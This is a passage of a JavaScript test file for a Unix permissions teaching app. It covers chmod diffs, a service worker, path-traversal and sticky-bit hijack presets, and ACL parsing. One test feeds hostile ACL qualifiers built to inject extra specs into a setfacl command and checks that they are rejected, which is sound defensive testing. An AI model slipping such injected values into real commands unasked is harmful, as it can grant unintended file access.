  equal(undoneMode, originalMode);
});

test('diff simulator apply and undo round-trip across all preset commands', () => {
  const presets = ['u+s', 'g+w', 'o-rwx', 'a=rX', 'go-w', '0750', '1777', '+t'];
  const startModes = [0o644, 0o755, 0o777, 0o1777, 0o4755];

  for (const start of startModes) {
    for (const preset of presets) {
      const objectType = preset === '1777' || preset === '+t' ? 'directory' : 'file';
      let diff;
      try {
        diff = engine.computeClauseDiff(start, preset, { objectType, umask: 0 });
      } catch (error) {
        continue;
      }
      // Apply then undo should return to start
      const applied = diff.afterMode;
      const undone = diff.beforeMode;
      equal(undone, start, `${preset} on ${start.toString(8)}`);
      // Re-applying the same diff to the applied mode and undoing should also work
      const diff2 = engine.computeClauseDiff(applied, engine.formatOctal(start), { objectType, umask: 0 });
      equal(diff2.afterMode, start);
    }
  }
});

test('service worker uses chmodmap-v20 cache with prefix scoping and ignoreSearch', () => {
  const source = readProjectFile('sw.js');
  ok(source.includes("CACHE_PREFIX + 'v20'"));
  equal(source.includes("CACHE_PREFIX + 'v12'"), false);
  equal(source.includes('caches.match('), false);
  ok(source.includes('ignoreSearch: true'));
  ok(source.includes("const CACHE_PREFIX = 'chmodmap-'"));
});

test('service worker activation deletes older chmodmap caches only', async () => {
  const source = readProjectFile('sw.js');
  const listeners = {};
  const deletedKeys = [];
  const openedCaches = [];

  const sandbox = {
    self: {
      addEventListener: (type, handler) => { listeners[type] = handler; },
      skipWaiting: () => Promise.resolve(),
      clients: { claim: () => Promise.resolve() },
      location: { origin: 'https://chmodmap.test' }
    },
    caches: {
      open: (name) => { openedCaches.push(name); return Promise.resolve({ addAll: () => Promise.resolve(), match: () => Promise.resolve(null), put: () => Promise.resolve() }); },
      keys: () => Promise.resolve(['chmodmap-v7', 'chmodmap-v8', 'chmodmap-v9', 'chmodmap-v10', 'chmodmap-v11', 'chmodmap-v12', 'other-app-v1', 'random-cache']),
      delete: (key) => { deletedKeys.push(key); return Promise.resolve(true); },
      match: () => Promise.reject(new Error('origin-wide caches.match is forbidden'))
    },
    fetch: () => Promise.resolve({ ok: true, clone() { return this; } }),
    URL,
    Promise
  };
  vm.runInNewContext(source, sandbox, { filename: 'sw.js' });

  const activateWaits = [];
  listeners.activate({ waitUntil: (promise) => activateWaits.push(promise) });
  equal(activateWaits.length, 1);
  await activateWaits[0];

  deepEqual(deletedKeys.sort(), ['chmodmap-v10', 'chmodmap-v11', 'chmodmap-v12', 'chmodmap-v7', 'chmodmap-v8', 'chmodmap-v9']);
  ok(openedCaches.every((name) => name === 'chmodmap-v20'));
});

test('diff simulator UI elements exist in index.html and are wired in app.js', () => {
  const html = readProjectFile('index.html');
  const app = readProjectFile('src/app.js');

  for (const id of [
    'diffPanel', 'diffCommandInput', 'diffSimulateButton', 'diffPresetRow',
    'diffError', 'diffResults', 'diffBeforeOctal', 'diffBeforeLs',
    'diffAfterOctal', 'diffAfterLs', 'diffBinaryStrip', 'diffStepsList',
    'diffAccessList', 'diffSecurityList', 'diffApplyButton', 'diffUndoButton'
  ]) {
    ok(html.includes(`id="${id}"`), `${id} missing from index.html`);
    ok(app.includes(`byId('${id}')`), `${id} not referenced in app.js`);
  }

  ok(html.includes('href="#diffPanel"'));
  ok(app.includes('engine.computeClauseDiff'));
  ok(app.includes('engine.computeAccessDelta'));
  ok(app.includes('engine.computeSecurityImpact'));
  ok(app.includes('renderDiffPresets'));
  ok(app.includes('simulateDiff'));
  ok(app.includes('applyDiffToWorkbench'));
  ok(app.includes('undoDiff'));
});

test('diff simulator rendering uses createElement and textContent, never innerHTML with user input', () => {
  const app = readProjectFile('src/app.js');

  // Extract the diff rendering functions
  const renderFns = ['renderDiffPresets', 'renderDiffBinaryStrip', 'renderDiffSteps', 'renderDiffAccess', 'renderDiffSecurity', 'simulateDiff'];
  for (const fnName of renderFns) {
    const start = app.indexOf(`function ${fnName}(`);
    ok(start !== -1, `${fnName} not found`);
    // Find the end of the function (next function declaration or end of file)
    const nextFn = app.indexOf('\n  function ', start + 1);
    const fnBody = nextFn === -1 ? app.slice(start) : app.slice(start, nextFn);
    equal(fnBody.includes('innerHTML'), false, `${fnName} uses innerHTML`);
    equal(fnBody.includes('insertAdjacentHTML'), false, `${fnName} uses insertAdjacentHTML`);
    equal(fnBody.includes('outerHTML'), false, `${fnName} uses outerHTML`);
    equal(fnBody.includes('document.write'), false, `${fnName} uses document.write`);
  }

  // Verify createElement and textContent are used
  ok(app.includes("document.createElement('button')"));
  ok(app.includes("document.createElement('div')"));
  ok(app.includes("document.createElement('span')"));
  ok(app.includes("document.createElement('code')"));
  ok(app.includes("document.createElement('strong')"));
  ok(app.includes("document.createElement('p')"));
  ok(app.includes('.textContent ='));
});

test('diff simulator CSS classes exist for all rendered elements', () => {
  const css = readProjectFile('styles.css');
  const requiredClasses = [
    '.diff-actions',
    '.diff-preset-row',
    '.diff-preset-chip',
    '.diff-results',
    '.diff-summary',
    '.diff-summary-card',
    '.diff-summary-label',
    '.diff-summary-value',
    '.diff-summary-ls',
    '.diff-summary-arrow',
    '.diff-section-label',
    '.diff-binary-strip',
    '.diff-bit-cell',
    '.diff-bit-cell.is-added',
    '.diff-bit-cell.is-removed',
    '.diff-bit-value',
    '.diff-bit-label',
    '.diff-bit-marker',
    '.diff-steps-list',
    '.diff-step-item',
    '.diff-step-clause',
    '.diff-step-transition',
    '.diff-step-bits',
    '.diff-access-list',
    '.diff-access-item',
    '.diff-access-item.is-gained',
    '.diff-access-item.is-lost',
    '.diff-access-actor',
    '.diff-access-action',
    '.diff-access-change',
    '.diff-security-list',
    '.diff-security-item',
    '.diff-empty-note'
  ];
  for (const cls of requiredClasses) {
    ok(css.includes(cls), `${cls} missing from styles.css`);
  }
});

test('diff simulator print styles hide interactive controls via the 1-page summary card approach', () => {
  const css = readProjectFile('styles.css');
  const printStart = css.indexOf('@media print');
  ok(printStart !== -1);
  const printCss = css.slice(printStart);
  // The unified print approach hides all body children except the print
  // summary card, so diff simulator controls are hidden automatically.
  ok(printCss.includes('body > *:not(.print-summary-card)'));
  ok(printCss.includes('.print-summary-card'));
});

test('diff simulator mobile responsive rules exist', () => {
  const css = readProjectFile('styles.css');
  ok(css.includes('@media (max-width: 430px)'));
  const mobileStart = css.indexOf('@media (max-width: 430px)');
  const mobileCss = css.slice(mobileStart);
  ok(mobileCss.includes('.diff-summary'));
  ok(mobileCss.includes('.diff-binary-strip'));
  ok(mobileCss.includes('.diff-access-item'));
});

test('diff preset chips meet 44px minimum touch target', () => {
  const css = readProjectFile('styles.css');
  ok(css.includes('.diff-preset-chip'));
  const chipMatch = css.match(/\.diff-preset-chip\s*\{([^}]+)\}/);
  ok(chipMatch);
  ok(chipMatch[1].includes('min-height: 2.75rem'));
});

test('no em dashes or en dashes in any project file', () => {
  const files = [
    'index.html',
    'styles.css',
    'src/chmod_engine.js',
    'src/acl_engine.js',
    'src/app.js',
    'sw.js',
    'README.md',
    'PRODUCT.md',
    'DESIGN.md',
    'LICENSE',
    'DEVPOST_SUBMISSION_PACK.md',
    'manifest.webmanifest',
    'tests/chmodmap.test.mjs'
  ];
  for (const file of files) {
    const content = readProjectFile(file);
    equal(/[\u2014\u2013]/.test(content), false, `${file} contains an em or en dash`);
  }
});

test('no unseeded Math.random() in runtime files', () => {
  const runtimeFiles = ['src/chmod_engine.js', 'src/acl_engine.js', 'src/app.js', 'sw.js'];
  for (const file of runtimeFiles) {
    const content = readProjectFile(file);
    equal(content.includes('Math.random('), false, `${file} contains Math.random()`);
  }
});

test('no external runtime URLs in any runtime file', () => {
  const runtimeFiles = [
    'index.html',
    'styles.css',
    'src/chmod_engine.js',
    'src/acl_engine.js',
    'src/app.js',
    'sw.js',
    'manifest.webmanifest'
  ];
  for (const file of runtimeFiles) {
    const content = readProjectFile(file);
    equal(/https?:\/\//.test(content), false, `${file} contains an external URL`);
  }
});

test('standalone h1 with no eyebrow, tagline, or kicker', () => {
  const html = readProjectFile('index.html');
  const h1Match = html.match(/<h1[^>]*>([^<]+)<\/h1>/);
  ok(h1Match);
  equal(h1Match[1].trim(), 'ChmodMap');
  equal(/class="[^"]*(eyebrow|kicker|tagline)/i.test(html), false);
});

test('path traversal: missing ancestor +x blocks read/write/exec even on 0777 leaf', () => {
  const segments = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'srv', mode: 0o755, objectType: 'directory' },
    { name: 'uploads', mode: 0o700, objectType: 'directory' },
    { name: 'runner.sh', mode: 0o777, objectType: 'file' }
  ];
  const result = engine.evaluatePathTraversal(segments, 'other');
  equal(result.blocked, true);
  equal(result.blockedHopIndex, 2);
  equal(result.leaf.reachable, false);
  equal(result.leaf.read, false);
  equal(result.leaf.write, false);
  equal(result.leaf.execute, false);
  equal(result.overall, 'blocked');
  ok(result.summary.includes('BLOCKED'));
  ok(result.summary.includes('uploads'));
  ok(result.summary.includes('0700'));

  const ownerResult = engine.evaluatePathTraversal(segments, 'owner');
  equal(ownerResult.blocked, false);
  equal(ownerResult.leaf.reachable, true);
  equal(ownerResult.leaf.read, true);
  equal(ownerResult.leaf.write, true);
  equal(ownerResult.leaf.execute, true);
});

test('path traversal: non-sticky 0777 parent allows other to unlink 0600 leaf, sticky 1777 blocks it', () => {
  const nonSticky = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'tmp', mode: 0o1777, objectType: 'directory' },
    { name: 'shared', mode: 0o777, objectType: 'directory' },
    { name: 'job.conf', mode: 0o600, objectType: 'file' }
  ];
  const result = engine.evaluatePathTraversal(nonSticky, 'other');
  equal(result.blocked, false);
  equal(result.hijack.canUnlink, true);
  equal(result.hijack.parentSticky, false);
  equal(result.hijack.status, 'hijack-risk');
  equal(result.overall, 'hijack-risk');
  ok(result.summary.includes('HIJACK RISK'));
  ok(result.summary.includes('0600'));

  const sticky = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'tmp', mode: 0o1777, objectType: 'directory' },
    { name: 'shared', mode: 0o1777, objectType: 'directory' },
    { name: 'job.conf', mode: 0o600, objectType: 'file' }
  ];
  const stickyResult = engine.evaluatePathTraversal(sticky, 'other');
  equal(stickyResult.blocked, false);
  equal(stickyResult.hijack.canUnlink, false);
  equal(stickyResult.hijack.parentSticky, true);
  equal(stickyResult.hijack.status, 'pass');
  equal(stickyResult.overall, 'pass');

  const ownerResult = engine.evaluatePathTraversal(sticky, 'owner');
  equal(ownerResult.hijack.canUnlink, true);
});

test('path traversal: setuid and world-writable escalation flags are detected', () => {
  const setuidWritable = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'usr', mode: 0o755, objectType: 'directory' },
    { name: 'bin', mode: 0o755, objectType: 'directory' },
    { name: 'helper', mode: 0o4777, objectType: 'file' }
  ];
  const result = engine.evaluatePathTraversal(setuidWritable, 'other');
  ok(result.escalationFlags.includes('setuid-writable'));
  equal(result.overall, 'hijack-risk');

  const setgidWritable = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'usr', mode: 0o755, objectType: 'directory' },
    { name: 'bin', mode: 0o755, objectType: 'directory' },
    { name: 'helper', mode: 0o2777, objectType: 'file' }
  ];
  const sgidResult = engine.evaluatePathTraversal(setgidWritable, 'group');
  ok(sgidResult.escalationFlags.includes('setgid-writable'));

  const safeSetuid = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'usr', mode: 0o755, objectType: 'directory' },
    { name: 'bin', mode: 0o755, objectType: 'directory' },
    { name: 'helper', mode: 0o4755, objectType: 'file' }
  ];
  const safeResult = engine.evaluatePathTraversal(safeSetuid, 'other');
  equal(safeResult.escalationFlags.includes('setuid-writable'), false);
});

test('path traversal: all 5 presets produce correct before and after hardening results', () => {
  equal(engine.PATH_TRAVERSAL_PRESETS.length, 5);

  const expected = {
    'ssh-key-leaky': {
      before: { owner: 'pass', group: 'exposed', other: 'exposed' },
      after: { owner: 'pass', group: 'blocked', other: 'blocked' }
    },
    'tmp-shared-hijack': {
      before: { owner: 'pass', group: 'hijack-risk', other: 'hijack-risk' },
      after: { owner: 'pass', group: 'pass', other: 'pass' }
    },
    'www-env-secrets': {
      before: { owner: 'pass', group: 'exposed', other: 'exposed' },
      after: { owner: 'pass', group: 'exposed', other: 'blocked' }
    },
    'cron-backup-escalation': {
      before: { owner: 'pass', group: 'hijack-risk', other: 'exposed' },
      after: { owner: 'pass', group: 'exposed', other: 'exposed' }
    },
    'uploads-traverse-blocked': {
      before: { owner: 'pass', group: 'blocked', other: 'blocked' },
      after: { owner: 'pass', group: 'blocked', other: 'blocked' }
    }
  };

  for (const preset of engine.PATH_TRAVERSAL_PRESETS) {
    const exp = expected[preset.id];
    ok(exp, 'missing expectation for ' + preset.id);
    for (const actor of ['owner', 'group', 'other']) {
      const before = engine.evaluatePathTraversal(preset.segments, actor);
      const after = engine.evaluatePathTraversal(preset.hardenedSegments, actor);
      equal(before.overall, exp.before[actor], preset.id + ' before ' + actor);
      equal(after.overall, exp.after[actor], preset.id + ' after ' + actor);
    }
  }
});

test('path traversal: preset lookup and hardening commands are exact', () => {
  const preset = engine.pathTraversalPresetById('ssh-key-leaky');
  ok(preset !== null);
  equal(preset.path, '~/.ssh/id_ed25519');
  equal(preset.segments.length, 3);
  equal(preset.hardenedSegments.length, 3);
  equal(preset.segments[1].mode, 0o755);
  equal(preset.hardenedSegments[1].mode, 0o700);
  equal(preset.segments[2].mode, 0o644);
  equal(preset.hardenedSegments[2].mode, 0o600);

  equal(engine.pathTraversalPresetById('nonexistent'), null);

  const hardened = engine.hardenedPathSegments('ssh-key-leaky');
  equal(hardened.length, 3);
  equal(hardened[1].mode, 0o700);
  equal(hardened[2].mode, 0o600);

  const commands = engine.pathHardeningCommands(preset.segments, preset.hardenedSegments);
  equal(commands.length, 2);
  ok(commands[0].octal.includes('0700'));
  ok(commands[0].octal.includes('.ssh'));
  ok(commands[1].octal.includes('0600'));
  ok(commands[1].octal.includes('id_ed25519'));

  const tmpPreset = engine.pathTraversalPresetById('tmp-shared-hijack');
  const tmpCommands = engine.pathHardeningCommands(tmpPreset.segments, tmpPreset.hardenedSegments);
  equal(tmpCommands.length, 1);
  ok(tmpCommands[0].octal.includes('1777'));
  ok(tmpCommands[0].octal.includes('/tmp/shared'));
});

test('path traversal: input validation rejects malformed segments and actors', () => {
  throws(() => engine.evaluatePathTraversal([], 'other'));
  throws(() => engine.evaluatePathTraversal([{ name: 'a', mode: 0o755, objectType: 'directory' }], 'other'));
  throws(() => engine.evaluatePathTraversal([{ name: '', mode: 0o755, objectType: 'directory' }, { name: 'b', mode: 0o644, objectType: 'file' }], 'other'));
  throws(() => engine.evaluatePathTraversal([{ name: 'a', mode: 0o10000, objectType: 'directory' }, { name: 'b', mode: 0o644, objectType: 'file' }], 'other'));
  throws(() => engine.evaluatePathTraversal([{ name: 'a', mode: 0o755, objectType: 'directory' }, { name: 'b', mode: 0o644, objectType: 'file' }], 'root'));
  throws(() => engine.evaluatePathTraversal([{ name: 'a', mode: 0o755, objectType: 'directory' }, { name: 'b', mode: 0o644, objectType: 'file' }], 'invalid'));
  throws(() => engine.hardenedPathSegments('nonexistent'));
});

test('path traversal: empirical cross-check against known POSIX semantics', () => {
  // Verify the engine matches documented POSIX behavior for traverse and sticky-bit rules.
  // A 0700 directory blocks all non-owner traverse regardless of leaf mode.
  const blockedSegments = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'home', mode: 0o755, objectType: 'directory' },
    { name: 'user', mode: 0o700, objectType: 'directory' },
    { name: 'secret', mode: 0o777, objectType: 'file' }
  ];
  for (const actor of ['group', 'other']) {
    const result = engine.evaluatePathTraversal(blockedSegments, actor);
    equal(result.blocked, true, actor + ' should be blocked by 0700 ancestor');
    equal(result.leaf.reachable, false);
    equal(result.leaf.read, false);
    equal(result.leaf.write, false);
    equal(result.leaf.execute, false);
  }
  const ownerResult = engine.evaluatePathTraversal(blockedSegments, 'owner');
  equal(ownerResult.blocked, false);
  equal(ownerResult.leaf.read, true);
  equal(ownerResult.leaf.write, true);
  equal(ownerResult.leaf.execute, true);

  // A non-sticky 0777 parent allows unlink regardless of leaf mode (POSIX: write+execute on parent permits delete).
  const hijackSegments = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'tmp', mode: 0o1777, objectType: 'directory' },
    { name: 'shared', mode: 0o777, objectType: 'directory' },
    { name: 'file', mode: 0o600, objectType: 'file' }
  ];
  const hijackResult = engine.evaluatePathTraversal(hijackSegments, 'other');
  equal(hijackResult.hijack.canUnlink, true);
  equal(hijackResult.overall, 'hijack-risk');

  // Sticky 1777 parent blocks non-owner unlink (POSIX: sticky restricts delete to file owner, dir owner, root).
  const stickySegments = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'tmp', mode: 0o1777, objectType: 'directory' },
    { name: 'shared', mode: 0o1777, objectType: 'directory' },
    { name: 'file', mode: 0o600, objectType: 'file' }
  ];
  const stickyResult = engine.evaluatePathTraversal(stickySegments, 'other');
  equal(stickyResult.hijack.canUnlink, false);
  equal(stickyResult.hijack.parentSticky, true);
  equal(stickyResult.overall, 'pass');

  // Owner can always unlink their own files even in a sticky directory.
  const stickyOwnerResult = engine.evaluatePathTraversal(stickySegments, 'owner');
  equal(stickyOwnerResult.hijack.canUnlink, true);

  // A 0644 leaf inside a 0700 directory is unreachable by other despite the world-readable leaf mode.
  const mythSegments = [
    { name: '/', mode: 0o755, objectType: 'directory' },
    { name: 'srv', mode: 0o755, objectType: 'directory' },
    { name: 'uploads', mode: 0o700, objectType: 'directory' },
    { name: 'runner.sh', mode: 0o644, objectType: 'file' }
  ];
  const mythResult = engine.evaluatePathTraversal(mythSegments, 'other');
  equal(mythResult.blocked, true);
  equal(mythResult.leaf.read, false);
  ok(mythResult.summary.includes('0700'));
});

test('path traversal lab UI elements exist in index.html and are wired in app.js', () => {
  const html = readProjectFile('index.html');
  const app = readProjectFile('src/app.js');

  for (const id of [
    'pathLabPanel', 'pathLabPresetRow', 'pathLabSegments', 'pathLabDiagram',
    'pathLabSummary', 'pathLabCommands', 'pathLabError',
    'pathLabHardenButton', 'pathLabUndoButton'
  ]) {
    ok(html.includes('id="' + id + '"'), 'index.html missing #' + id);
    ok(app.includes("byId('" + id + "')"), 'app.js missing byId for ' + id);
  }

  ok(html.includes('name="pathLabActor"'));
  ok(app.includes("querySelectorAll('input[name=\"pathLabActor\"]')"));
  ok(app.includes('renderPathLab'));
  ok(app.includes('evaluatePathTraversal'));
  ok(app.includes('pathHardeningCommands'));
  ok(app.includes('PATH_TRAVERSAL_PRESETS'));
});

test('path traversal lab rendering uses createElement and textContent, never innerHTML with user data', () => {
  const app = readProjectFile('src/app.js');
  const pathLabStart = app.indexOf('function renderPathLabPresets');
  const pathLabEnd = app.indexOf('function simulateDiff');
  ok(pathLabStart !== -1);
  ok(pathLabEnd !== -1);
  const pathLabCode = app.slice(pathLabStart, pathLabEnd);
  equal(pathLabCode.includes('innerHTML'), false, 'path lab code must not use innerHTML');
  ok(pathLabCode.includes('createElement'));
  ok(pathLabCode.includes('createElementNS'));
  ok(pathLabCode.includes('textContent'));
});

test('path traversal lab CSS classes exist for all rendered elements', () => {
  const css = readProjectFile('styles.css');
  for (const cls of [
    'path-lab-preset-row', 'path-lab-preset-button', 'path-lab-segments',
    'path-lab-segment-row', 'path-lab-segment-input', 'path-lab-diagram',
    'path-node-rect', 'path-node-name', 'path-node-mode', 'path-node-badge',
    'path-badge-pass', 'path-badge-blocked', 'path-badge-hijack', 'path-badge-exposed',
    'path-badge-text', 'path-arrow', 'path-lab-summary', 'path-lab-summary-card',
    'path-summary-pass', 'path-summary-blocked', 'path-summary-hijack-risk', 'path-summary-exposed',
    'path-summary-badge', 'path-lab-myth', 'path-lab-lesson', 'path-lab-leaf-details',
    'path-lab-commands', 'path-lab-command-card'
  ]) {
    ok(css.includes('.' + cls), 'styles.css missing .' + cls);
  }
});

test('path traversal lab preset buttons and inputs meet 44px minimum touch target', () => {
  const css = readProjectFile('styles.css').replace(/\/\*[\s\S]*?\*\//g, '');
  ok(/\.path-lab-preset-button\s*\{[^}]*min-height:\s*44px/.test(css), 'path-lab-preset-button needs min-height: 44px');
  ok(/\.path-lab-segment-input\s*\{[^}]*min-height:\s*44px/.test(css), 'path-lab-segment-input needs min-height: 44px');
  ok(/\.path-lab-actions \.button\s*\{[^}]*min-height:\s*44px/.test(css), 'path-lab-actions .button needs min-height: 44px at mobile');
});

test('path traversal lab print styles hide interactive controls via the 1-page summary card approach', () => {
  const css = readProjectFile('styles.css');
  const printStart = css.indexOf('@media print');
  ok(printStart !== -1);
  const printCss = css.slice(printStart);
  ok(printCss.includes('body > *:not(.print-summary-card)'));
  ok(printCss.includes('.print-summary-card'));
});

test('path traversal lab responsive rules exist for mobile viewports', () => {
  const css = readProjectFile('styles.css');
  const mobile780 = css.indexOf('@media (max-width: 780px)');
  ok(mobile780 !== -1);
  const afterMobile = css.slice(mobile780);
  ok(afterMobile.includes('.path-lab-preset-row'));
  ok(afterMobile.includes('.path-lab-segment-row'));
  const mobile430 = css.indexOf('@media (max-width: 430px)');
  ok(mobile430 !== -1);
  const after430 = css.slice(mobile430);
  ok(after430.includes('.path-lab-diagram'));
  ok(after430.includes('.path-lab-actions'));
});

test('path traversal engine exports are present and frozen', () => {
  ok(typeof engine.evaluatePathTraversal === 'function');
  ok(typeof engine.pathTraversalPresetById === 'function');
  ok(typeof engine.hardenedPathSegments === 'function');
  ok(typeof engine.pathHardeningCommands === 'function');
  ok(typeof engine.normalizePathSegments === 'function');
  ok(typeof engine.normalizePathActor === 'function');
  ok(typeof engine.pathActorClassName === 'function');
  ok(Array.isArray(engine.PATH_TRAVERSAL_PRESETS));
  ok(Object.isFrozen(engine.PATH_TRAVERSAL_PRESETS));
  deepEqual(engine.PATH_ACTORS, ['owner', 'group', 'other']);
});

test('ACL engine: permission text parsing and formatting round-trips all 8 values', () => {
  const cases = [
    [0, '---'], [1, '--x'], [2, '-w-'], [3, '-wx'],
    [4, 'r--'], [5, 'r-x'], [6, 'rw-'], [7, 'rwx']
  ];
  for (const [perms, text] of cases) {
    equal(aclEngine.formatPermText(perms), text, `format ${perms}`);
    equal(aclEngine.parsePermText(text), perms, `parse ${text}`);
    equal(aclEngine.formatPermOctal(perms), perms.toString(8), `octal ${perms}`);
    equal(aclEngine.permLetters(perms), text.replace(/-/g, ''), `letters ${perms}`);
  }
  throws(() => aclEngine.parsePermText('rrw'));
  throws(() => aclEngine.parsePermText('ab'));
  throws(() => aclEngine.parsePermText('rw'));
  throws(() => aclEngine.parsePermText('rwxq'));
  throws(() => aclEngine.formatPermText(8));
  throws(() => aclEngine.formatPermText(-1));
  throws(() => aclEngine.validatePerms(1.5));
});

test('ACL engine: entry normalization validates tags, qualifiers, and perms', () => {
  const valid = aclEngine.normalizeEntry({ tag: 'user', qualifier: 'deploybot', perms: 7 }, 0);
  equal(valid.tag, 'user');
  equal(valid.qualifier, 'deploybot');
  equal(valid.perms, 7);
  ok(Object.isFrozen(valid));

  const maskEntry = aclEngine.normalizeEntry({ tag: 'mask', qualifier: '', perms: 5 }, 0);
  equal(maskEntry.qualifier, '');

  throws(() => aclEngine.normalizeEntry({ tag: 'invalid', qualifier: '', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'user', qualifier: '', perms: 8 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'user', qualifier: 'a:b', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'user', qualifier: 'a b', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'user', qualifier: 'a,b', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'user', qualifier: 'a\\b', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'group', qualifier: 'x,y', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'mask', qualifier: 'name', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry({ tag: 'other', qualifier: 'name', perms: 7 }, 0));
  throws(() => aclEngine.normalizeEntry(null, 0));
  throws(() => aclEngine.normalizeEntry('user::rwx', 0));
});

test('ACL engine: setfaclCommand rejects comma qualifiers that would inject extra ACL specs', () => {
  const hostileEntries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'a,b', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  throws(() => aclEngine.setfaclCommand(hostileEntries, '/tmp/x'), /commas/);
  throws(() => aclEngine.normalizeAcl(hostileEntries), /commas/);

  const backslashEntries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'a\\b', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  throws(() => aclEngine.setfaclCommand(backslashEntries, '/tmp/x'), /backslashes/);
});

test('ACL engine: ACL structure validation enforces required base entries and mask', () => {
  const minimal = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  const normalized = aclEngine.normalizeAcl(minimal);
  equal(normalized.length, 3);
  ok(Object.isFrozen(normalized));

  // Named entries require a mask
  const withNamed = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'bob', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  throws(() => aclEngine.normalizeAcl(withNamed), /mask/);

  // Missing base entries
  throws(() => aclEngine.normalizeAcl([
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ]), /user::/);
  throws(() => aclEngine.normalizeAcl([
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ]), /group::/);
  throws(() => aclEngine.normalizeAcl([
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 }
  ]), /other::/);

  // Duplicate entries
  throws(() => aclEngine.normalizeAcl([
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: '', perms: 5 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ]), /duplicate/);

  // Empty and too many
  throws(() => aclEngine.normalizeAcl([]));
  throws(() => aclEngine.normalizeAcl('not an array'));
  const tooMany = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  for (let i = 0; i < 40; i += 1) {
    tooMany.push({ tag: 'user', qualifier: 'user' + i, perms: 7 });
  }
  throws(() => aclEngine.normalizeAcl(tooMany), /at most/);
});

test('ACL engine: isMaskedEntry correctly identifies which entries the mask clamps', () => {
  equal(aclEngine.isMaskedEntry({ tag: 'user', qualifier: '', perms: 7 }), false);
  equal(aclEngine.isMaskedEntry({ tag: 'user', qualifier: 'bob', perms: 7 }), true);
  equal(aclEngine.isMaskedEntry({ tag: 'group', qualifier: '', perms: 7 }), true);
  equal(aclEngine.isMaskedEntry({ tag: 'group', qualifier: 'devs', perms: 7 }), true);
  equal(aclEngine.isMaskedEntry({ tag: 'mask', qualifier: '', perms: 7 }), false);
  equal(aclEngine.isMaskedEntry({ tag: 'other', qualifier: '', perms: 7 }), false);
});

test('ACL engine: exhaustive 8x8 effective-rights truth table for all masked entry types', () => {
  // For every combination of entry perms (0-7) and mask perms (0-7), verify:
  // - named user: effective = entry & mask
  // - owning group: effective = entry & mask
  // - named group: effective = entry & mask
  // - user::: effective = entry (NEVER masked)
  // - other::: effective = entry (NEVER masked)
  // - mask::: effective = mask itself
  let combinations = 0;
  for (let entryPerms = 0; entryPerms <= 7; entryPerms += 1) {
    for (let maskPerms = 0; maskPerms <= 7; maskPerms += 1) {
      const entries = [
        { tag: 'user', qualifier: '', perms: entryPerms },
        { tag: 'user', qualifier: 'named', perms: entryPerms },
        { tag: 'group', qualifier: '', perms: entryPerms },
        { tag: 'group', qualifier: 'namedg', perms: entryPerms },
        { tag: 'mask', qualifier: '', perms: maskPerms },
        { tag: 'other', qualifier: '', perms: entryPerms }
      ];
      const result = aclEngine.computeEffective(entries);
      const expected = entryPerms & maskPerms;

      const userObj = result.find((r) => r.tag === 'user' && r.qualifier === '');
      const namedUser = result.find((r) => r.tag === 'user' && r.qualifier === 'named');
      const groupObj = result.find((r) => r.tag === 'group' && r.qualifier === '');
      const namedGroup = result.find((r) => r.tag === 'group' && r.qualifier === 'namedg');
      const maskEntry = result.find((r) => r.tag === 'mask');
      const otherObj = result.find((r) => r.tag === 'other');

      // user:: is NEVER masked
      equal(userObj.effective, entryPerms, `user:: ${entryPerms.toString(8)} mask ${maskPerms.toString(8)}`);
      equal(userObj.masked, false, `user:: masked flag ${entryPerms.toString(8)}`);

      // other:: is NEVER masked
      equal(otherObj.effective, entryPerms, `other:: ${entryPerms.toString(8)} mask ${maskPerms.toString(8)}`);
      equal(otherObj.masked, false, `other:: masked flag ${entryPerms.toString(8)}`);

      // named user IS masked
      equal(namedUser.effective, expected, `named user ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);
      equal(namedUser.masked, true, `named user masked flag ${entryPerms.toString(8)}`);
      equal(namedUser.clamped, expected !== entryPerms, `named user clamped ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);

      // owning group IS masked
      equal(groupObj.effective, expected, `group:: ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);
